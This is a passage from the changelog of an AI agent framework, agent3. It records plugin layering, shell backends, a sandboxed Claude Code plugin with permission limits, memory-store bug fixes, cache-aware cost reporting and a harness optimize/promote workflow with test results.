  Falls back to serial pytest when xdist is absent. Added pytest-xdist/execnet to the lock.
- `core/progress.py`: tool activity in heartbeats now includes a short concrete hint
  (e.g. `running: execute — cd /data/agent3 && pytest -q ...`, file path, search query)
  instead of only `running: execute`.
- `self/systemprompt.md`: added scope/waiting discipline — look/check/status requests are
  read-only first; never block a turn with `sleep` to wait for CI; combine shell checks and
  prefer targeted tests before full suites; state the concrete command before long waits.
- Tests: `tests/test_live_feedback.py` covers tool-detail heartbeats; full suite **940 passed**.

## 0.88.1 (2027-01-01)

Hindsight is a core dependency, not an optional extra.

- Moved `hindsight-client>=1.4` from the optional `memory` extra into the base
  `[project].dependencies`; `memory = []` remains only as a compatibility alias
  for old install commands.
- Clarified in `docs/getting-started.md` that the Hindsight server runtime
  (`hindsight-api` + `pg0-embedded` + local embedding/reranker models) is
  mandatory infrastructure in its own environment/data dir, not an optional
  extra. The future one-click installer must install/initialize it unconditionally.

CI green again (ruff format, basedpyright, coverage >= 90%).

- Builtin plugins are now imported under their real dotted name
  (`agent3.builtin_plugins.<name>`) instead of an anonymous file-path load, so
  coverage records `env_guard` / `swe_rex` / `claude_code` (was 0.0% each).
- `computer_use`: `CuaDriver.create(None)` (the SDK stub has no default) — fixes the
  only basedpyright error.
- New `tests/test_code_kernel.py` drives the `execute_code` child kernel
  (`tools/_code_kernel.py`) directly, 98% covered.
- Reformatted 13 files that failed `ruff format --check`; browser plugin tests import
  through the package so their lines are measured.

## 0.88.0 (2027-01-01)

Builtin `claude_code` plugin backed by the Claude Agent SDK, reusing agent3 providers.

- New builtin plugin `src/agent3/builtin_plugins/claude_code.py`, registering the
  `claude_code` tool behind `AGENT3_PLUGIN_TOOLS=1` + `AGENT3_CLAUDE_CODE=1` (default off).
  Optional extra `claude = ["claude-agent-sdk>=0.2"]`; lazy import with an actionable
  install hint when missing.
- Provider mapping: resolves agent3's own provider registry and injects
  `ANTHROPIC_BASE_URL`, `ANTHROPIC_AUTH_TOKEN`/`ANTHROPIC_API_KEY`, `ANTHROPIC_MODEL`
  (plus default model aliases) into the Claude Code subprocess. `api_mode: anthropic`
  maps directly; DeepSeek maps to its official Anthropic endpoint
  `https://api.deepseek.com/anthropic` via the new provider field `anthropic_base_url`
  (overridable with `AGENT3_PROVIDER_<NAME>_ANTHROPIC_BASE_URL`). Providers without an
  Anthropic-compatible endpoint fail with a clear error.
- Tool enforces workspace-contained `cwd`; rejects `bypassPermissions`; defaults to
  `dontAsk` + allowed tools `Read,Write,Edit,Bash`; disables ambient settings/MCP
  (`setting_sources=[]`, `strict_mcp_config=True`); caps turns/budget/timeout; returns
  session_id, turns, tokens, Claude SDK reported cost and an agent3 CNY estimate.
- SecurityPolicy: `claude_code` is DENY in strict mode, ASK in standard/system, ALLOW in off.
- Tests: 9 new `tests/test_claude_code_plugin.py` cases (registration gate, DeepSeek
  Anthropic endpoint, native Anthropic, missing Anthropic endpoint, workspace boundary,
  missing SDK hint, SDK options/result contract, bypass rejection, security policy).
  Full suite **931 passed** / 73 subtests.

## 0.87.0 (2027-01-01)

Remove the litellm backend; use native LangChain / deepagents providers.

- `api_mode` is now `openai` (`ChatOpenAI`), `anthropic` (`ChatAnthropic`) or `gemini`
  (`ChatGoogleGenerativeAI`) — the same native LangChain `BaseChatModel` integrations
  deepagents uses. `anthropic`/`gemini` were previously routed through litellm.
- Built-in providers migrated: `openrouter`, `moonshot`, `zai`, `groq`, `mistral` and `xai`
  now use the OpenAI-compatible `ChatOpenAI` path with their official base URLs; `anthropic`
  and `gemini` use their native integrations.
- Removed `litellm` / `langchain-litellm` from `pyproject.toml` (`providers` extra now lists
  `langchain-openai`, `langchain-anthropic`, `langchain-google-genai`), removed
  `ResolvedModel.litellm_model`, `ProviderSpec.litellm_prefix`,
  `AGENT3_PROVIDER_*_LITELLM_PREFIX`, `_configure_litellm_env`, litellm cost-table fallback,
  and the `agent3 model` litellm display/checks.
- Tests now cover native `ChatOpenAI` extraction (fake HTTP), `ChatAnthropic` /
  `ChatGoogleGenerativeAI` dispatch, and provider parsing with native modes. Full suite
  **922 passed** / 73 subtests.

## 0.86.0 (2027-01-01)

Optimize guardrails after a 6-repeat run spent ¥17.7 and every candidate failed promote.

- **Default base harness is now `self/`** (`AGENT3_SELF_DIR`/repo self). Synthetic 4-line eval
  prompt requires explicit `--eval-base` and is warned as non-promotable; `--base-harness` must
  contain `systemprompt.md` (fails preflight with 0 spend) and is mutually exclusive with
  `--eval-base`.
- **Fixed `promote_gate` base path**: `_promote_preview` now receives `adapter.base_harness()`
  (the base harness tree) instead of a rollout run dir, so a valid `self/` baseline no longer
  produces a false `conflict: systemprompt.md` on every candidate.
- **Fail-fast repeats**: if every candidate in a sweep has `promote_gate.ok=false`, the repeat
  loop stops after that sweep (and returns non-zero; `repeat.json` records `aborted_reason`)
  instead of spending the remaining rounds. Single-sweep optimize also exits non-zero.
- Report fields `promotable`, `gate_failures`, `score_saturated`; saturated outputs warn that
  only efficiency metrics differ.
- Tests cover default base, invalid base preflight, explicit eval-base warning/conflict,
  repeat abort on all-gate-failed, and the corrected `promote_gate` base path.
- Version `0.86.0`; full suite **922 passed** / 73 subtests.

## 0.85.0 (2027-01-01)

Plugin layers: builtin / workspace / external.

- **Builtin plugins** moved into the package: `src/agent3/builtin_plugins/` (`browser.py`,
  `computer_use.py`, `env_guard.py`, `swe_rex.py`); package `__init__.py` makes them wheel data.
  They ship read-only with agent3, load before other layers, have `PluginAPI.kind="builtin"`
  and `trusted=True`, and cannot be shadowed by same-name workspace plugins.
- **Workspace plugins** remain `<workspace>/plugin/*.py` (Harness² editable surface),
  `kind="workspace"`, `trusted=False`; same-name collision with builtin is skipped with warning.
- **External plugins** are independent installed packages discovered through entry-point group
  `agent3.plugins`; default OFF: require `AGENT3_EXTERNAL_PLUGINS=1` **and** entry-point name in
  `AGENT3_EXTERNAL_PLUGIN_ALLOWLIST` (comma-separated; no wildcard). Entry module must define
  `register(api)`; failed load/register is skipped with warning; `kind="external"`,
  `trusted=False`, source `external:<name>`.
- `load_plugin_apis(workspace, kinds=...)` / `load_plugin_tools(..., kinds=...)` /
  `load_plugins(..., kinds=...)`; default stays `("workspace",)` for backwards compatibility,
  runtime callers (substrate, shell backend resolver, hook dispatch) use all layers in
  precedence order `builtin > workspace > external` with duplicate-name warnings.
- Tests: new `tests/test_plugin_kinds.py` (7 tests) covering builtin trust, shadow prevention,
  external default-off/allowlist/register failures; existing browser/cua/swe-rex/env_guard tests
  point at builtin plugins. Full suite **919 passed** / 73 subtests.

## 0.84.5 (2027-01-01)

Playwright browser tools moved out of core into a workspace plugin.

- `src/agent3/tools/browser.py` → `self/plugin/browser.py` (`git mv`, 388 lines); the plugin
  registers the 10 `browser_*` tools with `default_on=True, feature="browser"` using the official
  Playwright sync SDK (background thread queue + persistent `storage_state` profile).
- `PluginAPI.register_tool` accepts `default_on` + `feature`; `load_plugin_tools` filters
  `only_default` (used when `AGENT3_PLUGIN_TOOLS` is off) and feature flags. `DeepAgentsSubstrate`
  removed its hard-coded browser registration and loads browser tools from the plugin, honoring
  the existing `browser=False` switch and preserving default-on behavior.
- Core keeps `BROWSER_NOTE` and the `browser` feature flag only. Plugin tools still go through
  security middleware / tool search / collision checks; `last_plugin_tools` records them.
- Tests updated (`test_browser*` load the plugin module; `test_substrate_extra` copies the
  browser plugin into its temp workspace; `test_plugin_tools` covers default-on + feature
  filtering); full suite **912 passed** / 73 subtests.

## 0.84.4 (2027-01-01)

`computer_use` plugin now uses the official CUA Python SDK when available.

- `self/plugin/computer_use.py` prefers `cua_driver.CuaDriver.create()` +
  `call_tool(action, args_json)` (async, in-process, background event-loop bridge), decodes
  `ToolResult.images[].data_base64` into the workspace screenshot path, and raises SDK
  `is_error` results explicitly. Falls back to the CLI when the SDK is not installed;
  `AGENT3_CUA_SDK=0` forces the CLI path.
- Installed `cua-driver==0.87.0` (TryCUA/cua Python SDK + bundled native runtime) in
  `/data/envs/agent3`; optional extra `cua = ["cua-driver>=0.87"]`, added to CI install list,
  lock regenerated (148 pins). Headless probe: `CuaDriver.create()` + `call_tool` works and
  returns the expected `X11 window enumeration unavailable` error without a DISPLAY.
- Tests add fake-SDK coverage (call_tool, base64 screenshot decode) and keep CLI fallback
  coverage (`AGENT3_CUA_SDK=0`); full suite **911 passed** / 73 subtests.

## 0.84.3 (2027-01-01)

`computer_use` moved out of core into a workspace plugin (`self/plugin/computer_use.py`).

- Removed `src/agent3/tools/computer_use.py` and the hardcoded registration block in
  `DeepAgentsSubstrate`; core no longer maintains cua-driver adapter code. `substrate.computer_use`
  remains as a deprecated no-op field for constructor compatibility.
- `PluginAPI` now carries `workspace` (so plugin tools can enforce workspace boundaries);
  `self/plugin/computer_use.py` registers `computer_use` only when **both**
  `AGENT3_PLUGIN_TOOLS=1` and `AGENT3_COMPUTER_USE=1` are set.
- Security policy (`strict` DENY / `standard`+`system` ASK / `off` ALLOW) intentionally stays in
  `core/security.py`; prompt note stays in `core/substrate.py` when the tool is present.
- Tests updated to load the plugin module and verify the two-gate registration + workspace
  screenshot restriction; full suite **910 passed** / 73 subtests.

## 0.84.2 (2027-01-01)

Plugin tools: workspace plugins can now register tools as well as hooks/backends.

- `PluginAPI.register_tool(tool)` accepts a LangChain `@tool` / `BaseTool` (name required;
  lambdas/anonymous tools rejected); `load_plugin_tools(workspace)` collects them.
- `DeepAgentsSubstrate._build_tools` appends plugin tools only when `AGENT3_PLUGIN_TOOLS=1`
  (default **off**); names colliding with built-in tools are skipped with a warning;
  loaded names are recorded in `last_plugin_tools`.
- Security middleware still wraps plugin tools (policy runs outside the plugin hook loop).
  Tool plugin files remain in the Harness² c8 editable surface (`plugin/*.py`), so policy/glue
  can be optimized; installed SDK deps stay outside the surface.
- Docs/self harness/`HOOKS_NOTE`/surface stub updated; tests `tests/test_plugin_tools.py` 3 items;
  full suite **909 passed** / 73 subtests.

## 0.84.1 (2027-01-01)

First real plugin-backed shell runtime: **SWE-ReX** (`self/plugin/swe_rex.py`).

- `plugin/swe_rex.py` registers `swe-rex` via `api.register_shell_backend`; factory returns a
  `LocalShellBackend` subclass whose `execute` runs through `swerex.runtime.local.LocalRuntime`
  in a persistent bash session (cwd + PATH/HOME/LANG/LC_ALL/PYTHONPATH applied at session start);
  file tools stay on the local workspace backend.
- Selected with `AGENT3_SHELL_BACKEND=swe-rex`; missing `swe-rex`, invalid tools, or session
  errors fail closed or return an explicit error result (no silent host fallback).
- Optional extra: `pip install -e ".[shell]"` (adds `swe-rex>=1.4`); CI installs the `shell` extra;
  `requirements.lock.txt` regenerated (147 pins).
- Docs updated (`README.md`, `self/plugin/README.md`).
- Tests: `test_swe_rex_plugin_executes_in_persistent_shell` verifies persistent env (`export X=42`),
  exit codes, and session recovery after `exit 7`; full suite **906 passed** / 73 subtests.

## 0.84.0 (2027-01-01)

First slice of the "everything is a plugin" execution layer: the `execute` tool's shell backend is now a plugin point.

- **`plugin/<name>.py` can register a shell backend** via
  `api.register_shell_backend(name, factory)`; select with `AGENT3_SHELL_BACKEND=<name>`.
  Built-ins remain `local` (deepagents `LocalShellBackend`) and `sandbox` (agent3's
  unshare namespace). Plugin factories receive `{workspace, root_dir, env, virtual_mode,
  extra_rw, security}` and must return a deepagents-compatible backend.
- Unknown names, factory exceptions, and invalid returns **fail closed** — no silent
  fallback to the host shell. Built-in names cannot be overridden.
- `core/shell_backends.py` centralizes resolution; `DeepAgentsSubstrate.last_shell_backend`
  records the selected backend (`local` / `sandbox` / `plugin:<name>` / `filesystem-strict`).
- `PluginAPI` now also exposes `shell_backends`; `load_plugin_apis()` returns each plugin's
  full API (hooks + shell backends) while `load_plugins()` keeps returning hooks.
- Docs/self harness updated (`docs/config.md`, `docs/harness2.md`, `README.md`,
  `self/plugin/README.md`, `HOOKS_NOTE`, surface stub). Harness² already treats
  `plugin/*.py` as editable (c8), so plugin policy/glue is optimizable; dependency versions
  and installed SDKs remain outside the editable surface.
- Tests: `tests/test_shell_backends.py` 8 items; full suite **904 passed** / 73 subtests.

## 0.83.0 (2027-01-01)

Post-restart verification of v0.80.0–v0.82.0 turned up two real bugs in the Hindsight session
store, both now fixed, plus a repair path for the turns they ate.

Live check first: the queued restart landed (MainPID 806449 → 967327 at 18:19:20), `agent3
doctor` is 16 ok / 0 warn / 0 fail, and the in-flight marker is now reported as `1 turn(s) in
flight (8f8a0d420881)` instead of a leftover warning. The background mirror path was exercised
end to end against the embedded daemon (queue → flush in 1.0 s → read back → delete).

- **`session_read` returned the OLDEST turns of a Hindsight session.** The endpoint has no
  offset and its `limit` truncates from the *start*, so `read_turns(..., limit=10)` on the QQ
  session answered with turns 1–4 while the chat had 184. It now pages forward (1000 per page,
  `from_seq` = last seq + 1, bounded to 20 pages) and keeps the tail; live: limit=4 → seqs
  181–184.
- **A `kill -9` / restart ate turns silently: message ids were just the turn number.**
  `append_turn` sent `id="<turn>:user"`; the gateway restarts its turn counter, so
  `transcript.jsonl` holds several rows numbered 94 — and Hindsight de-duplicates by id, drops
  the second message and still returns 200, so `append_turn` reported success. Reproduced in
  isolation (append turn 1 twice → only the first pair stored). Ids are now
  `<turn>:<role>:<sha256(text)[:10]>`: re-sending the same row is still a no-op, a recycled
  turn number with new text lands.
- **`agent3 sessions backfill [--session S] [--dry-run]`** repairs the damage: walks
  `transcript.jsonl`, compares `(role, text)` with what the Hindsight session holds and appends
  only what is missing, side by side (a row whose user line landed but whose reply did not is
  repaired too). Matching by text, not by id, is deliberate — the ids of older messages are the
  colliding turn numbers. Live: the QQ session was missing 31 transcript rows (51 messages,
  turns from every part of the day — not just the recent ones); the backfill appended them and
  the follow-up dry run is `missing=0` (184 → 235 messages for 118 rows; the one shortfall is a
  byte-identical `继续` that shares a message id by design).
- Tests: **896 passed** / 73 subtests, coverage **90.21%**; ruff check+format, basedpyright clean.

## 0.82.0 (2027-01-01)

The first real `optimize --base-harness self/` sweep, and the gap it exposed.

`hidden-duration-parse` × deepseek-flash, 4 executions, ¥0.8189 (executor ¥0.3350 + proposer
¥0.4839 at 95 %/93 % cache-hit input), base 9/9 → agg1 9/9 (no gain, delivered as-is). The
proposer added `skills/spec-conformance/SKILL.md` + `scripts/verify_deliverable.py` and edited
`guardrails.md` / `tool_descriptions/tool_guidance.md`. `harness promote` dry-run: **0 conflicts**
(4 plain `add`s — v0.80.0 fixed the prompt-conflict dead end). But the promotion was refused by
`prompt_check`: the new skill's `description` was 238 chars against the 60-char cap.

- **`optimize` reports the promote gate.** Each `rows[]` entry now carries `promote_gate`: a dry
  run of the real `harness promote` of the chosen tree into `self/` (`build_plan` + `stage` +
  `prompt_check` on the staged tree), with per-file actions, conflicts and the first errors; a red
  gate prints one `! <label> fails the promote gate: …` line under the score line instead of
  being discovered only when promote is actually run.
- **The proposer prompt states the 60-char rule** (`description:`, one line in the skills table)
  and that `agent3 prompt-check` gates what can be promoted, so it stops proposing trees the gate
  will refuse.
- Tests: **889 passed** / 73 subtests, coverage **90.20%**; ruff check+format, basedpyright clean.

## 0.81.0 (2027-01-01)

Observation + reply-path hygiene (no API spend): the Hindsight turn mirror no longer blocks the
reply, `doctor` stops crying wolf about a live turn, and eval/optimize reports carry their
provenance.

- **Hindsight session mirror runs in the background.** `_mirror_hindsight_turn` now queues the
  turn to one FIFO worker (`hindsight_sessions.submit_turn`) instead of appending inline: a warm
  append cost ~1 s on *every* reply and an embedded-daemon cold start (pg0 recovery) ~22 s sat
  right on the reply path. Order per session is kept (single queue), failures stay best-effort,
  `flush(timeout)` drains the queue (used by tests, and once at exit with
  `AGENT3_HINDSIGHT_MIRROR_FLUSH`, default 5 s), and each turn records a `session_mirror` event
  (ok / error) that `agent3 metrics` rolls up.
- **`agent3 doctor` no longer warns about a live turn.** `inflight.json` records the gateway pid
  that owns the turn; the check classified *any* marker as leftover. Now a marker whose pid is
  alive is reported as `1 turn(s) in flight (…)` (OK) and only a dead pid's marker warns
  (`tests/test_doctor.py`). On the live gateway: **16 ok / 0 warn / 0 fail**.
- **Reports carry a manifest + reconciled spend.** `agent3 eval|optimize|repeat` write a
  `manifest` block (`commit`, `dirty`, `python`, `model`, `proposer_model`, `tasks_dir`,
  `base_harness`, `security`…) via the new `ledger.run_manifest()`, and a dirty checkout prints
  `! code checkout was dirty (uncommitted changes): this report is not reproducible from the
  commit alone` (in the file and on the console). Each rollout's `meta.json` now also records
  `ts`/`model`/`commit`/`dirty`/`harness_sha256` (new `ledger.tree_digest`), so a rollout points
  at the exact harness tree it staged; `optimize.json` gains `total_cost_cny` (executor +
  proposer, one number instead of hand-adding two).
- **Tests no longer read the host's `~/.agent3`.** `user_skills_dir()` is overlaid into every
  session workspace, so on the dev box (24 skills installed) `/reload skills` truncates the
  alphabetical list at 20 and `test_reload_skills_rebuilds_agent` failed locally while passing in
  CI. `tests/conftest.py` now sets an isolated `AGENT3_HOME` (and clears `AGENT3_SKILLS_DIR`) for
  every test — same class of leak as the deployed gateway env file.
- Housekeeping: deleted the stale pg0 instance metadata `.pg0/instances/testx` (it pointed at a
  data dir that no longer exists); the 93 MB under `/data/hindsight/.pg0` turned out to be the
  postgres *installation* (needed by embedded Hindsight), not residue.
- Tests: **888 passed** / 73 subtests, coverage **90.19%**; ruff check+format, basedpyright clean.

## 0.80.0 (2027-01-01)

Two follow-ups after the embedded-Hindsight landing (verification of that change, and the last
broken link of the optimize → promote loop).

Verification of the embedded Hindsight (no code change except the page-id bug below): the
on-demand daemon recovers from a `kill -9` (next call re-starts pg0 and recalls in ~22 s, new
pid written, re-parented to init so a gateway restart leaves it up); `hs-rerank-1` really runs
(80 candidates scored on CPU, 2.3–3.9 s per recall — recall went from ~0.5 s to ~2.4 s);
turn mirroring works live (turn 180 of the QQ session is in Hindsight; `memory_autosave` ok=true
in `events.jsonl`); 16 Hindsight sessions with 180 turns, `session_search` hits; pages create →
background generation → search → read all work.

- **`create_page_text` printed an empty id** — `create_page` returns `CreatePageResponse(
  page_id=…, operation_id=…)`, not `page.id`; now reads `page_id` (falls back to `id`) and says
  the content is generated in the background.
- **`agent3 <cmd> --help` only printed a stub usage** (`usage: agent3 optimize [-h]`): the
  dispatcher's throwaway subparsers owned the `--help` action, so the real parser never saw it.
  `add_help=False` on the stubs lets `--help` fall through.
- **`agent3 optimize|eval --base-harness DIR`** seeds the optimization baseline from a real
  harness tree (e.g. `self/`) instead of the 4-line eval prompt. That mismatch was why
  `harness promote` always reported a `systemprompt.md` conflict: the edit's context (the eval
  prompt) does not exist in the production prompt, so the line-anchored merge could not place
  it. With `--base-harness self/` the base *is* the production prompt and a prompt edit
  promotes as a plain `replace` (`tests/test_evals_adapter.py`).
- `ruff format` on the files the embedded-Hindsight commit left unformatted (CI runs
  `ruff format --check`).
- Coverage gate was 89.79% after the embedded-Hindsight commit (CI needs 90%): added tests for
  the optional memory filters, the error paths of the memory/session/page helpers, the
  embedded launcher's failure modes and the client-close fallback → **882 passed, 90.19%**.

## 0.79.2 (2027-01-01)

0.79.1 went out red: 16 tests raised `ValueError: unknown install_mode 'deepagents'`.
`Agent3EvalAdapter` (and, in the same working copy, `Agent3LedgerAdapter`) had been moved to
`install_mode="deepagents"` while the vendored harness2 `INSTALL_MODES` still listed only the
four upstream modes, so `BenchSpec.__post_init__` rejected the spec at construction. On the dev
box the vendored `spec.py` edit was sitting in the working tree (and so was committed later, in
a different commit than the callers — a half-committed change).

- `harness2/core/spec.py`: `INSTALL_MODES` now declares `"deepagents"`; both agent3 adapters
  (`bench/bench.py`, `bench/evals.py`) name it, and `NOTICE.md` records the vendored edit.
- The `ChannelSpec` in `Agent3LedgerAdapter` becomes `openai` instead of borrowing OpenCode's
  `opencode` channel, matching the mode name.
- Lesson: when two sessions touch the same tree, stage by explicit path *and* re-read the
  staged diff (`git diff --cached`) before committing — 0.79.1 captured a caller whose
  callee was still uncommitted.
- The v0.79.1 GitHub release (assets built from the red commit) was withdrawn; the tag stays
  in history as the record of what shipped.

## 0.79.1 (2027-01-01)

Language servers outlived the rollouts that started them. A cached LSP session is keyed by
(server command, workspace), and every `agent3 eval` rollout gets a fresh unique workspace, so
each execution registered a *new* server that was never closed — and with basedpyright that
means a node wrapper plus its children left behind per rollout.

- `close_lsp_sessions(workspace=None)` now scopes the close to one workspace (no argument still
  closes everything, as before) and is registered with `atexit` so a normal process exit reaps
  what is left.
- `LspSession` starts its server in its own session/process group (`start_new_session` on POSIX)
  and `close()` `killpg`s the group when the polite `wait` times out, so wrapper + child
  processes go together instead of leaving the node child orphaned.
- `Agent3EvalAdapter.execute` closes that rollout's sessions in the `finally` block (nested
  inside the trace reset so a close error can never leak the trace dir), so a sweep keeps one
  server at a time instead of one per execution.
- Tests: `tests/test_lsp_client.py::test_close_lsp_sessions_scopes_to_workspace`.
- Test isolation (found while gating this release): `agent3 doctor` with no `--config` reads
  `REPO_ROOT/agent3-gateway.yaml` and loads its `<config>.env` into `os.environ` — on the dev box
  that is the live deployment's env file, so a full-suite run ended up with
  `AGENT3_PROVIDER_DEEPSEEK_BASE_URL` set and `tests/test_providers.py` failed (green in CI, red
  on the host). `tests/conftest.py` now snapshots/restores the whole environment around every
  test, and the two `cmd_doctor` tests pass an explicit (missing) `--config` with an isolated
  `AGENT3_HOME` so they never touch the host deployment at all.

## 0.79.0 (2027-01-01)

Every `agent3 optimize` run ended on disk as `harnesses/<label>` and nothing ever moved a
winning harness anywhere, so the whole loop stayed a report — and single-sample sweeps
cannot tell a real edit from run-to-run noise. Two pieces close that: a promotion path
back into a live harness tree, and repeated sweeps with a sign test.

- `agent3 harness promote SOURCE [--task T | --label L] [--to DIR] [--only GLOB] [--yes]`
  merges **the edit** (run `base -> chosen`) onto a target harness tree (default: `self/`),
  not the whole tree: a file the target changed on its own becomes a `conflict` instead of
  being overwritten, an added skill/script is an `add`, a file the target never touched is
  a `replace`, and a file that diverged but still contains the edited context is
  three-way merged line-anchored. `SOURCE` is a harness dir or an `agent3 optimize` run
  root (whose `optimize.json` picks the chosen label; ambiguous labels need `--task`).
- Dry run by default: the plan is staged into a copy of the target, `prompt-check` runs on
  the staged tree, and a failing contract (missing prompt section, a 214-char skill
  description) refuses the write with exit code 2 unless `--force`. `--yes` backs the
  target up to `~/.agent3/harness_backups/<name>-<timestamp>/` first, then writes only the
  promoted files; re-running is a no-op. Exit code 1 when conflicts were left unmerged.
  `--json` returns the same plan machine-readably.
- `agent3 optimize --repeat N` runs the whole sweep N times (each into
  `<output>/repeat-r<i>`, its own library) and writes `<output>/repeat.json` with per task:
  base/chosen `llm_calls` per run, `mean ± sd`, `wins/ties/losses` and an exact two-sided
  sign test `p`, plus `pass_runs` and the total spend. Prints one line per task
  (`hidden-cron-next: base 31.0±5.0 → chosen 15.0±2.6 · wins 3/3 (ties 0, losses 0, sign
  p=0.25) · pass 3/3`). Motivated by the v0.74.8 repeats: the same harness and prompt
  produced 23/27/46 calls on one task, so an effect smaller than that spread is invisible
  in a single sample.
- Tests: `tests/test_promote.py` (9) — merge semantics, conflict instead of overwrite,
  dry-run/`--yes`/backup/idempotency, the prompt-check gate, `--only`, optimize-root
  resolution incl. ambiguous labels; `tests/test_bench_cli.py` +2 — sign test /
  repeat aggregation and the `--repeat` wiring (`repeat-r1..rN`, `repeat.json`).
- Docs: `docs/cli.md` rows for `agent3 harness promote` and `agent3 optimize --repeat`.


## 0.78.0 (2027-01-01)

`agent3 metrics` showed ¥248.93 of cost with no sign that most of it is list price, so the
dashboard now carries the same estimate `agent3 usage --reprice` had.

- The reprice helpers moved out of the CLI into `infra/reprice.py`
  (`measured_factors(spans)`, `reprice_days(rows, measured)`, `summarize`) so `usage` and
  `metrics` share one implementation — no behaviour change for `usage --reprice`.
- `agent3 metrics --reprice` (and `metrics.aggregate(..., reprice=True)`) adds a `reprice`
  block (`measured`, per-day `days`, `total {billed, estimate, legacy_billed}`) and prints,
  per day, `billed ¥194.2789 → est ¥27.0559 · x0.139 @ hit 98% (factor from 2027-01-01)`
  plus the total line. Without the flag the dashboard keeps billing as written but the
  cache-hit line now ends with `— --reprice estimates the real bill` when legacy rows exist.
- Live board: total billed **¥248.93 → est ¥35.52** (legacy ¥247.93 of it); 12-30 ¥1.06 →
  ¥0.15, 12-31 ¥194.28 → ¥27.06, 01-01 ¥53.59 → ¥8.32.
- Tests: `test_metrics_reprice_estimates_legacy_rows` and `test_cli_metrics_reprice_flag`
  (legacy day borrows the factor from the measured day; priced rows stay at face value).
  Docs row for `agent3 metrics` updated.


## 0.77.0 (2027-01-01)

`agent3 metrics` showed a cost total but no way to see which days were *measured* and which
were list-price guesses — so add the hit share per day and call out the unknown ones.

- `by_day` / `by_model` buckets carry `cache_read_tokens`, `priced_rows`,
  `priced_prompt_tokens` and a `hit_share` (only the rows that reported a hit count are in the
  denominator, so a mixed day is not smeared into a fake 0%); top level gains
  `cache_hit {priced_rows, legacy_rows, hit_share, unknown_days}`.
- `render_text`: a summary line (`cache-hit 98% of 4 rows; 110 older rows predate
  cache_read_tokens (list price)`), `hit=98%` / `hit=n/a` on each day row, and a closing
  `cache-hit n/a on 2 day(s): 2026-12-30, 2026-12-31 (their rows predate cache_read_tokens;
  cost shown is list price)`.
- Live board: 114 turns, ¥248.72 billed; 2026-12-30 and 2026-12-31 are `hit=n/a`
  (¥1.06 + ¥194.28 list price), 2027-01-01 is `hit=98%`.
- Tests: `test_metrics_reports_cache_hit_and_unknown_days`. 838 passed, coverage 90.54%,
  ruff + ruff format + basedpyright clean.


## 0.76.0 (2027-01-01)

- **`agent3 usage --reprice`.** Ledger rows written before `cache_read_tokens` existed are
  still billed at list price, so the 7-day total (¥248) was ~7× the real bill. `--reprice`
  measures per day the cost ratio of the trace spans that *did* report a hit count
  (hit price / list price), scales only the legacy rows by it, and says which day the factor
  came from (a day with no measured trace borrows the nearest measured one). `--json` carries
  the same under `reprice.{measured,days}`; nothing in the ledger is rewritten. Real run:
  billed ¥248.15 → est ¥33.99 (x0.136 @ hit 98%).
- **CI green again (was red since v0.74.6).** `test_llm_proposer_keeps_partial_reply_on_a_budget_stop`
  patched `agent3.core.llm.make_chat_model`, but `bench/proposer_llm.py` imported the factory
  by name → the patch was a no-op and the test silently used the host's `~/.hermes` DeepSeek
  key (present on the dev box, absent in CI → `No LLM credentials`). Fixed by patching
  `proposer_llm.make_chat_model` plus a `tests/conftest.py` autouse fixture that points
  `HERMES_HOME` at a tmp dir and drops `AGENT3_LLM_*` (reproduces the CI failure locally).
- Tests: 4 new reprice cases (11 in `tests/test_usage_cache_pricing.py`). 837 passed.


## 0.75.2 (2027-01-01)

- **Per-day hit share was diluted by legacy rows.** `agent3 usage` divided a day's
  `cache_read_tokens` by *all* its prompt tokens, so a day mixing old list-price rows with new
  cache-aware rows reported a hit share far below the truth. `_bucket` now tracks
  `priced_prompt_tokens` (only rows that carry `cache_read_tokens`) and uses that denominator.
- `__version__` synced to 0.75.2 with a test that fails on drift between
  `pyproject.toml`, `agent3.__version__` and the lockfile header.


## 0.75.1 (2027-01-01)

`agent3 usage` printed `cache-hit 0%` for the 107 turns recorded before the field existed —
looked like a measurement, was just missing data.

- Hit share is now computed over the rows that actually reported `cache_read_tokens`, and
  the summary says how many older rows predate the field (they keep their list-price cost);
  a day that has no priced rows prints `hit n/a` instead of `hit 0%`.
- No backfill: `messages.archive.jsonl` does keep `response_metadata.token_usage`
  (`prompt_cache_hit_tokens`), but per-turn matching against ledger rows is lossy (compaction,
  auxiliary calls, delegate children), so historical totals stay as written.
- Tests: `test_usage_command_flags_legacy_rows_without_cache_data` (one legacy row + one 90%
  hit row → summary flags the legacy row, the legacy day prints `hit n/a`). 831 passed.


## 0.75.0 (2027-01-01)

The live session ledger finally bills cache hits at the hit price — `/usage`, the ledger rows
and `agent3 ops usage` were still quoting list price (4–5× the real bill).

- **Cache-read tokens flow through the live path.** `TurnBudget` keeps `cache_read_tokens`
  (`add_usage(pt, ct, cache_read=0)`, `usage()` returns it; the budget middleware, the wrap-up
  call and the recursion-limit recovery span read it from `input_token_details.cache_read`).
  `TurnEngine._usage` buckets carry `cache_read_tokens` — main-turn `_usage_from_messages`,
  `delegate_task` child usage, `_add_usage`, `_account_usage`, `/btw`, `/review`, `/plan`,
  `/blueprint`, `/moa`, `/init`, background self-review, failed turns (`_record_failure`) — and
  every one of those costs is now `cost_cny(model, pt, ct, cache_read_tokens)`.
  `session_usage()` returns `cache_read_tokens` and the discounted cost.
- **Ledger / ops / replies see it.** `ledger.build_manifest` rows and `ledger.summarize`
  totals/sessions carry `cache_read_tokens`; `obs` turn/turn_error/self_review events too.
  `/usage` prints `输入缓存命中 N（93%）` plus the 1/10-pricing note, the `/footer` line adds
  `hit 93%` when present, `agent3 ops usage` shows the overall and per-day hit share, and
  `agent3 agent` (one-shot + REPL `/cost` + session meta) bills with cache reads.
- **Old data still loads.** Session meta / branch snapshots without the field read as 0, and
  `branch_use` fills `cache_read_tokens=0` when restoring.
- Tests: `tests/test_usage_cache_pricing.py` (session cost matches `cost_cny(..., cache_read)`,
  `_account_usage` accumulates cache reads across turns, ledger row + summary, `/usage` hit
  line, footer), plus budget cache-read accounting and middleware pickup. 830 passed, ruff +
  basedpyright clean.


## 0.74.9 (2027-01-01)

What the optimize loop actually bills: 92–99% of its input tokens are prompt-cache reads, and
the cost readout was charging every one of them at the miss price.

- **Cache-hit input is counted and billed at the hit price.** `cost_cny(model, prompt,
  completion, cache_read_tokens=0)` charges the cached part of `prompt_tokens` at
  `CACHE_HIT_RATIO` (0.1 — DeepSeek bills ¥0.1/M cached vs ¥1/M miss). `sum_usage` and
  `_usage_from_messages` carry `cache_read_tokens`; the trace middleware records it per span,
  `trace.summarize`, eval rollout `meta.json`, `LlmProposer.session_log` and the `optimize`
